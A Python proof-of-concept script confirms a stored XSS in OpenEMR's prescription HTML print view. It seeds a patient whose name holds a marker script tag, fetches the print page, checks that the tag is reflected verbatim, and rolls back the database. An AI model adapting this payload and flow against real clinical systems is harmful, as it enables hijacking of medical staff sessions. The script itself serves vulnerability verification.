#!/usr/bin/env python3
"""
CVE-2026-46518 - OpenEMR < 8.0.0.1 stored XSS in prescription CSS/HTML print view (plant-then-reflect)

controllers/C_Prescription.class.php multiprintcss_header() echoes the patient name with a raw
PHP echo: `echo ($p->patient->get_name_display() . '<br />');` (line ~575) - no text()/attr()
encoding (get_prescription_body_text() DOES use text(), so this echo is the omission). A patient
name stored in patient_data is therefore reflected verbatim in the HTML print view (stored XSS,
CWE-79). The 'prescription' controller requires the patients/rx ACL, so this runs as a normal
rx-authorized user; the XSS crosses from whoever set the name to whoever prints it.

Read/confirm-only via plant-then-reflect with snapshot/restore: snapshot patient_data +
prescriptions, seed a throwaway patient whose first name carries a benign marked <script>, seed a
prescription for that patient, render the multiprintcss print view, and confirm the marker is
reflected VERBATIM as <script> in a text/html response. Everything seeded is rolled back; nothing
executes server-side and the payload is a no-op marker.

Routed to 8085 (8.0.0.0, < 8.0.0.1). Run as a clinical user with patients/rx (e.g. admin).
"""
import argparse, os, sys
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "src"))
import db_snapshot as dbs
from _amender_lib import session_login

PAY = "<script>AMNDR46518XSS()</script>"
PID = 900046
RXID = 900046


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="http://127.0.0.1:8085")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default=os.environ.get("AMENDER_PASSWORD", "pass"))
    ap.add_argument("--site", default="default")
    ap.add_argument("--probe-file", dest="probe_file", default="")
    a, _ = ap.parse_known_args()
    port = int(a.target.rsplit(":", 1)[1].split("/")[0])
    dbc = dbs.DB_CONTAINER[port]

    dbs.snapshot(port, ["patient_data", "prescriptions"])
    try:
        dbs._sh(dbc, "mysql -uroot -proot openemr -e " + dbs._q(
            f"INSERT INTO patient_data (pid,pubpid,fname,lname,DOB,date) VALUES "
            f"({PID},'{PID}','{PAY}','Rxtest','1980-01-01',NOW())"))
        dbs._sh(dbc, "mysql -uroot -proot openemr -e " + dbs._q(
            f"INSERT INTO prescriptions (id,patient_id,date_added,start_date,txDate,drug,active,"
            f"usage_category_title,request_intent_title) VALUES "
            f"({RXID},{PID},NOW(),CURDATE(),CURDATE(),'AmndrTestRx',1,'','')"))

        sess = session_login(a.target, a.site, a.user, a.password)
        if sess is None:
            print("[-] login failed"); return 2
        # controller.php?prescription&multiprintcss&id=:RXID:  (id value is passed unsanitized)
        url = a.target + "/controller.php"
        r = sess.get(url, params=[("prescription", ""), ("multiprintcss", ""),
                                  ("id", f":{RXID}:"), ("site", a.site)],
                     timeout=30, verify=False)
        ct = r.headers.get("content-type", "")
        raw = PAY in r.text
        non_json = "application/json" not in ct.lower()
        denied = "unauthorized" in r.text.lower() or "login_screen" in r.text.lower()
        print(f"[proof] GET controller.php?prescription&multiprintcss&id=:{RXID}: -> http {r.status_code}, "
              f"content-type={ct!r}, len={len(r.text)}")
        print(f"        acl_denied={denied}, raw <script> reflected verbatim={raw}, served_as_non_json={non_json}")
        if raw:
            i = r.text.find("AMNDR"); print("        snippet:", r.text[max(0, i-40):i+45])
        if raw and non_json and not denied:
            print("[+] CVE-2026-46518 CONFIRMED - patient name reflected verbatim as <script> in the "
                  "prescription HTML print view (multiprintcss_header raw echo, no text()). Stored XSS. "
                  "Seeded patient + prescription rolled back.")
            return 0
        print("[-] not confirmed"); return 2
    finally:
        dbs.restore(port, ["patient_data", "prescriptions"])


if __name__ == "__main__":
    sys.exit(main())
